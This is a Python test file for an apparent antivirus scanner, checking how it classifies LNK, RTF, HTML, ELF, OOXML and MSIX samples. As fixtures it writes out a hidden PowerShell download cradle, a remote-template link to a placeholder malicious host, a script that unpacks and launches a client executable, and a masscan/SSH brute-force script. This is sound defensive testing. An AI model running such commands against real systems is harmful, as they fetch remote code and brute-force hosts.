"""非 PE 结构化格式链（LNK/RTF/HTML/OLE/Base64-PE）的回归测试。"""

from __future__ import annotations

import base64
import io
import json
import struct
import zipfile

from dreamav.scan.formats import analyze, find_embedded_pe


def _minimal_pe() -> bytes:
    """构造一个只满足 PE 头/节表合法性检查的最小 PE（不要求可执行）。"""
    buf = bytearray(0x400)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x80)
    pe = 0x80
    buf[pe:pe + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe + 4, 0x14C, 1, 0, 0, 0, 0xE0, 0x0102)
    struct.pack_into("<H", buf, pe + 24, 0x10B)
    # 一个节表项（只要求能放下）
    sec = pe + 24 + 0xE0
    buf[sec:sec + 8] = b".text\x00\x00\x00"
    struct.pack_into("<IIII", buf, sec + 8, 0x1000, 0x1000, 0x200, 0x200)
    return bytes(buf)


def test_lnk_hidden_powershell_download_is_malicious():
    command = (
        "powershell.exe -w hidden -nop -noni -exec bypass -c "
        "$w=New-Object Net.WebClient;"
        "$w.DownloadString('https://example.invalid/a.txt')"
    )
    data = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 64 + command.encode("utf-16-le")
    finding = analyze(data, "invoice.lnk")
    assert finding is not None
    assert finding.kind == "lnk"
    assert finding.verdict == "malicious"


def test_normal_app_lnk_is_not_flagged():
    data = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 64 + (
        r"C:\Program Files\Vendor\app.exe --startup"
    ).encode("utf-16-le")
    assert analyze(data, "app.lnk") is None


def test_rtf_object_activation_is_suspicious():
    data = (
        b"{\\rtf1\\ansi{\\object\\objemb{\\*\\objclass Equation.3}"
        b"{\\*\\objdata 0105000002000000}{\\objupdate}}}"
    )
    finding = analyze(data, "invoice.rtf")
    assert finding is not None
    assert finding.kind == "rtf"
    assert finding.verdict in ("suspicious", "malicious")


def test_html_unescape_chain_is_suspicious():
    data = (
        b'<html><script>document.write(unescape("%3Cscript%3E'
        b'document.write(unescape(%25253Cscript%25253E))%3C/script%3E"))</script></html>'
    )
    finding = analyze(data, "invoice.html")
    assert finding is not None
    assert finding.kind == "html"
    assert finding.verdict == "suspicious"


def test_base64_encoded_pe_is_malicious():
    payload = base64.b64encode(_minimal_pe())
    data = b"const payload = '" + payload + b"';\n"
    finding = analyze(data, "loader.txt")
    assert finding is not None
    assert finding.kind == "base64"
    assert finding.verdict == "malicious"


def test_find_embedded_pe_after_zero_padding():
    pe = _minimal_pe()
    data = b"\x00" * 0x1000 + pe
    assert find_embedded_pe(data) == 0x1000


def test_plain_text_is_not_a_format_hit():
    assert analyze(b"hello world\n" * 100, "readme.txt") is None


def test_empty_ole_temp_container_is_not_flagged():
    # 仅含 Root Entry 的空 CFB/OLE 容器（~DF*.TMP 等 Office 临时文件）不是可疑证据
    data = base64.b64decode(
        "0M8R4KGxGuEAAAAAAAAAAAAAAAAAAAAAPgADAP7/CQAGAAAAAAAAAAAAAAABAAAAAQAAAAAAAAAA"
        "EAAA/v///wAAAAD+////AAAAAAAAAAD/////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "///////////////////////////////////////////////////////////////////////////9"
        "/////v//////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "////////////////////////////////////////////////////////////////////////////"
        "/////////////////////////////////////////////////////////////////////////1IA"
        "bwBvAHQAIABFAG4AdAByAHkAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAWAAUA////////////////AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        "/v///wAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAD///////////////8AAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAP///////////////wAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA////////"
        "////////AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    )
    assert len(data) == 1536
    assert analyze(data, "~DFE4E40A55AEFDB488.TMP") is None


def _elf_header(*, bits: int = 32, e_type: int = 2, machine: int = 40,
                shoff: int = 0, shnum: int = 0) -> bytes:
    buf = bytearray(0x100)
    buf[0:4] = b"\x7fELF"
    buf[4] = 1 if bits == 32 else 2
    buf[5] = 1  # little endian
    buf[6] = 1
    struct.pack_into("<HH", buf, 16, e_type, machine)
    if bits == 32:
        struct.pack_into("<I", buf, 0x20, shoff)
        struct.pack_into("<H", buf, 0x30, shnum)
    else:
        struct.pack_into("<Q", buf, 0x28, shoff)
        struct.pack_into("<H", buf, 0x3C, shnum)
    return bytes(buf)


def test_non_x86_elf_executable_without_markers_is_low_confidence_only():
    # 非 x86 ELF（如 cuDNN 内层 ARM64 fatbin）不能仅凭架构判恶意：无可用引擎/模型不是恶意证据
    finding = analyze(_elf_header(bits=32, machine=40), "drop.bin")
    assert finding is not None
    assert finding.kind == "elf"
    assert finding.verdict == "suspicious"
    assert finding.score < 0.75
    assert "elf_non_x86_low_confidence" in finding.signals


def test_iot_arch_elf_executable_with_botnet_markers_is_malicious():
    raw = _elf_header(bits=32, machine=40) + b"\x00" * 64 + b"mirai\x00gafgyt"
    finding = analyze(raw, "drop.bin")
    assert finding is not None
    assert finding.kind == "elf"
    assert finding.verdict == "malicious"


def test_stripped_x86_elf_executable_is_suspicious():
    finding = analyze(_elf_header(bits=32, machine=3, shoff=0, shnum=0), "drop.bin")
    assert finding is not None
    assert finding.kind == "elf"
    assert finding.verdict == "suspicious"


def test_elf_shared_library_is_not_flagged():
    finding = analyze(_elf_header(bits=64, machine=40, e_type=3), "libfoo.so")
    assert finding is None


def _zip_bytes(files: dict[str, bytes | str]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, content in files.items():
            archive.writestr(name, content)
    return buffer.getvalue()


def _ooxml(files: dict[str, bytes | str] | None = None) -> bytes:
    base: dict[str, bytes | str] = {
        "[Content_Types].xml": b"<Types/>",
        "_rels/.rels": b"<Relationships/>",
        "word/document.xml": b"<w:document/>",
    }
    if files:
        base.update(files)
    return _zip_bytes(base)


def test_ooxml_remote_attached_template_is_suspicious():
    rels = (
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" '
        b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        b'Target="http://evil.invalid/template.dotm" TargetMode="External"/></Relationships>'
    )
    finding = analyze(_ooxml({"word/_rels/settings.xml.rels": rels}), "invoice.docx")
    assert finding is not None
    assert finding.kind == "ooxml"
    assert finding.verdict == "suspicious"
    assert "ooxml_external_attachedtemplate" in finding.signals


def test_ooxml_normal_external_hyperlink_is_not_flagged():
    rels = (
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId9" '
        b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
        b'Target="https://example.com/docs" TargetMode="External"/></Relationships>'
    )
    assert analyze(_ooxml({"word/_rels/document.xml.rels": rels}), "notes.docx") is None


def test_ooxml_vba_relationship_to_unparseable_ole_is_suspicious():
    rels = (
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId2" '
        b'Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" '
        b'Target="randombin.bin"/></Relationships>'
    )
    fake_cfb = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 512
    data = _ooxml({
        "word/_rels/document.xml.rels": rels,
        "word/randombin.bin": fake_cfb,
    })
    finding = analyze(data, "macro.docx")
    assert finding is not None
    assert finding.kind == "ooxml"
    assert finding.verdict == "suspicious"
    assert "ooxml_vba_project" in finding.signals


def test_msix_psf_script_extracting_and_starting_public_exe_is_suspicious():
    config = {
        "applications": [{
            "id": "APP",
            "startScript": {
                "scriptPath": "fix.ps1", "showWindow": False,
                "waitForScriptToFinish": False,
            },
        }],
    }
    script = (
        '$path = "C:\\Users\\Public\\Client\\client32.exe"\r\n'
        'cmd /c "7za.exe e C:\\Users\\Public\\a.7z -oC:\\Users\\Public\\Client -p123456"\r\n'
        'Start-Process $path\r\n'
    )
    data = _zip_bytes({
        "AppxManifest.xml": "<Package/>",
        "config.json": json.dumps(config),
        "fix.ps1": script,
    })
    finding = analyze(data, "package.msix")
    assert finding is not None
    assert finding.kind == "msix"
    assert finding.verdict == "suspicious"
    assert "msix_psf_archive_extract" in finding.signals


def test_msix_psf_benign_maintenance_script_is_not_flagged():
    config = {"applications": [{"startScript": {"scriptPath": "fix.ps1", "showWindow": False}}]}
    data = _zip_bytes({
        "AppxManifest.xml": "<Package/>",
        "config.json": json.dumps(config),
        "fix.ps1": "$ErrorActionPreference='Stop'; Write-Output 'repair complete'",
    })
    assert analyze(data, "package.msix") is None


def _elf32_pie_with_interp() -> bytes:
    buf = bytearray(_elf_header(bits=32, e_type=3, machine=3))
    buf.extend(b"\x00" * 128)
    phoff = 52
    struct.pack_into("<I", buf, 0x1C, phoff)
    struct.pack_into("<H", buf, 0x2A, 32)   # phentsize
    struct.pack_into("<H", buf, 0x2C, 1)    # phnum
    struct.pack_into("<IIIIIIII", buf, phoff,
                     3, 0, 0, 0, 0, 0, 0, 0)  # PT_INTERP
    return bytes(buf)


def test_pie_executable_with_interp_and_ransom_note_is_malicious():
    data = _elf32_pie_with_interp() + (
        b"Your files are encrypted. Download TOR browser at https://torproject.org; "
        b"RSA_public_encrypt Encrypting [%s]"
    )
    finding = analyze(data, "ransom.bin")
    assert finding is not None
    assert finding.kind == "elf"
    assert finding.verdict == "malicious"
    assert "elf_ransomware_note_encryptor" in finding.signals


def test_shell_masscan_bruteforce_script_is_detected():
    from dreamav.scan.scripts import SUSPICIOUS_THRESHOLD
    from dreamav.scan.scripts import analyze as script_analyze

    script = (
        b"#!/bin/bash\n"
        b"sudo ./masscan --range \"$1\".0.0.0/8 --ports \"$2\" --max-rate \"$3\" -oG open.lst\n"
        b"./spirit banner\n"
        b"./spirit brute\n"
        b"head -n20 found.ssh\n"
    )
    result = script_analyze(script, "scan.sh")
    assert result.score >= SUSPICIOUS_THRESHOLD
    assert "shell_masscan_bruteforce" in result.signals
